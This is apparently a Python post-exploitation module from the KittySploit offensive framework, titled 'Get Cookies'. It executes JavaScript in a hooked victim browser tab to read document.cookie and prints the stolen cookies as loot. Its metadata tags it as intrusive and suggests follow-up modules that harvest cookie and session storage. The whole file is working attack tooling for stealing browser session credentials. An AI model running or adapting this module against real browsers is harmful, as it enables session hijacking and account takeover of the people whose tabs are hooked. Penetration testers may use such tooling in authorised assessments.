#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Read document.cookie on the active browser session."""

from kittysploit import *

from lib.post.browser.session import BrowserSessionMixin


class Module(Post, BrowserSessionMixin):
    __info__ = {
        "name": "Get Cookies",
        "description": "Return document.cookie from the hooked browser tab",
        "author": "KittySploit Team",
        "browser": Browser.ALL,
        "platform": Platform.ALL,
        "session_type": SessionType.BROWSER,
        "tags": ["browser", "cookies", "gather", "post"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["loot"],
            "chain": {
                "suggested_followups": [
                    "post/browser/gather/cookies_storage_inventory",
                    "post/browser/gather/get_session_storage",
                ],
            },
        },
    }

    def check(self):
        return self.browser_check()

    def run(self):
        cookies = self.send_js_and_wait_for_response("document.cookie")
        if cookies:
            print_success(f"Cookies: {cookies}")
            return True
        print_error("Failed to retrieve cookies")
        return False